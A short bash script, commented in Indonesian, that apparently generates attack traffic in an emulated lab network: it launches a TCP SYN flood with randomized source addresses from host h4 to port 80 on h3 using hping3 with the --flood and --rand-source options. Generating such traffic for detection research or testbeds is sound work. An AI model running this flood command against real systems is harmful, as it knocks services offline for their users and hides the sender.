#!/usr/bin/env bash
# TCP SYN Flood (alamat sumber diacak) dari h4 ke h3:80.
# Pemakaian: SESSION_ID=<id> ./traffic/gen_syn_flood.sh [durasi=60]
set -euo pipefail
source "$(dirname "$0")/_lib.sh"
run_attack syn_flood "${1:-60}" h4 hping3 -S --flood -p 80 --rand-source "$TARGET_IP"
